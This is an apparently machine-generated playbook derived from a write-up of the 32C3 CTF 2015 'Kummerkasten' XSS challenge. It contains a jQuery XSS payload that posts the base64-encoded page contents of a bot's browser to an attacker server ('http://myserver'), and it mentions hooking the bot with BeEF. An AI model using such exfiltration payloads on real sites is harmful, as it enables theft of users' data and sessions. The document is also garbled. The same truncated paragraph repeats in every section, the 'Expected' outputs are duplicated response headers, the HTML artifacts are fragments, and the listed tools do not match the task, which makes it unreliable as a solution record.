# 32C3 CTF 2015 : Kummerkasten

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2700508B982F78DF`
> Repository: ctfs/write-ups-2015
> Original path: 32c3-ctf-2015/web/kummerkasten-300/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/32c3-ctf-2015/web/kummerkasten-300/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 32 C 3 CTF 2015
**Difficulty:** 

## Description

by 0xBADCA7 Strangely, this 32c3 CTF task weighted 300 points (while *ITD* was "only" 150) however it was a ~~simple~~ straightforward XSS. You're given a page like this: Your team* is nearly arbitrary (just a basic filter) and the injectable field is the message itself. It is possible to inject right away. Clearly, there's a bot reading all the messages so the first thing right off the bat I did was to hook in BeEF. The bot appeared in the logs shortly and then disconnected. I wasn't really disappointed as the original page already contained jQuery code so coding payloads would be a cakewalk. First I dumped the current page the bot was seeing: The bot returned this: document.cookie was empt

## Concept

by 0xBADCA7 Strangely, this 32c3 CTF task weighted 300 points (while *ITD* was "only" 150) however it was a ~~simple~~ straightforward XSS. You're given a page like this: Your team* is nearly arbitrary (just a basic filter) and the injectable field is the message itself. It is possible to inject right away. Clearly, there's a bot reading all the messages so the first thing right off the bat I did was to hook in BeEF. The bot appeared in the logs shortly and then disconnected. I wasn't really disappointed as the original page already contained jQuery code so coding payloads would be a cakewalk. First I dumped the current page the bot was seeing: The bot returned this: document.cookie was empt

## Objective

Reproduce the documented solution for 32C3 CTF 2015 : Kummerkasten and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

netcat, binwalk

## Phases

### analysis: Write-up

by 0xBADCA7 Strangely, this 32c3 CTF task weighted 300 points (while *ITD* was "only" 150) however it was a ~~simple~~ straightforward XSS. You're given a page like this: Your team* is nearly arbitrary (just a basic filter) and the injectable field is the message itself. It is possible to inject right away. Clearly, there's a bot reading all the messages so the first thing right off the bat I did was to hook in BeEF. The bot appeared in the logs shortly and then disconnected. I wasn't really dis

```javascript
$.post('http://myserver', {'a': btoa($('body')[0].innerHTML)})
```

**Expected:** HTTP/1.1 200 OK
Server: MSLC
Date: Sun, 28 Dec 2015 08:50:04 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Vary: Accept-Encoding
Status: 200 OK
Cache-Control: no-cache
Access-Control-Allow-Origin: *
Access-Control-Allow-Headers: Origin, X-Requested-With, Content-Type, Accept
Access-Control-Allow-Methods: GET, POST, PUT
...
HTTP/1.1 200 OK
Server: MSLC
Date: Sun, 28 Dec 2015 08:50:04 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Vary: Accept-Encoding
Status: 200 OK
Cache-Control: no-cache
Access-Control-Allow-Origin: *
Access-Control-Allow-Headers: Origin, X-Requested-With, Content-Type, Accept
Access-Control-Allow-Methods: GET, POST, PUT

### analysis: Write-up (command 2)

by 0xBADCA7 Strangely, this 32c3 CTF task weighted 300 points (while *ITD* was "only" 150) however it was a ~~simple~~ straightforward XSS. You're given a page like this: Your team* is nearly arbitrary (just a basic filter) and the injectable field is the message itself. It is possible to inject right away. Clearly, there's a bot reading all the messages so the first thing right off the bat I did was to hook in BeEF. The bot appeared in the logs shortly and then disconnected. I wasn't really dis

Documented artifact:

    
      
        
          
            Toggle navigation
            
            
            
          
          Admin
        
        
          
            Comments
            Bugs
          
          
	
	  HACK - Token
	
        
      
    </

**Expected:** HTTP/1.1 200 OK
Server: MSLC
Date: Sun, 28 Dec 2015 08:50:04 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Vary: Accept-Encoding
Status: 200 OK
Cache-Control: no-cache
Access-Control-Allow-Origin: *
Access-Control-Allow-Headers: Origin, X-Requested-With, Content-Type, Accept
Access-Control-Allow-Methods: GET, POST, PUT
...
HTTP/1.1 200 OK
Server: MSLC
Date: Sun, 28 Dec 2015 08:50:04 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Vary: Accept-Encoding
Status: 200 OK
Cache-Control: no-cache
Access-Control-Allow-Origin: *
Access-Control-Allow-Headers: Origin, X-Requested-With, Content-Type, Accept
Access-Control-Allow-Methods: GET, POST, PUT

### analysis: Write-up (command 3)

by 0xBADCA7 Strangely, this 32c3 CTF task weighted 300 points (while *ITD* was "only" 150) however it was a ~~simple~~ straightforward XSS. You're given a page like this: Your team* is nearly arbitrary (just a basic filter) and the injectable field is the message itself. It is possible to inject right away. Clearly, there's a bot reading all the messages so the first thing right off the bat I did was to hook in BeEF. The bot appeared in the logs shortly and then disconnected. I wasn't really dis

Documented artifact:

  
    
    
    

    
    
    

    Admin
    

    

  

  

    
    
    

    
      
        
          
            Toggle navigation
            
            
            
          
          Admin
        
        <div id="navbar" class="collaps

**Expected:** HTTP/1.1 200 OK
Server: MSLC
Date: Sun, 28 Dec 2015 08:50:04 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Vary: Accept-Encoding
Status: 200 OK
Cache-Control: no-cache
Access-Control-Allow-Origin: *
Access-Control-Allow-Headers: Origin, X-Requested-With, Content-Type, Accept
Access-Control-Allow-Methods: GET, POST, PUT
...
HTTP/1.1 200 OK
Server: MSLC
Date: Sun, 28 Dec 2015 08:50:04 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Vary: Accept-Encoding
Status: 200 OK
Cache-Control: no-cache
Access-Control-Allow-Origin: *
Access-Control-Allow-Headers: Origin, X-Requested-With, Content-Type, Accept
Access-Control-Allow-Methods: GET, POST, PUT

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `32c3-ctf-2015/web/kummerkasten-300/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/32c3-ctf-2015/web/kummerkasten-300/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
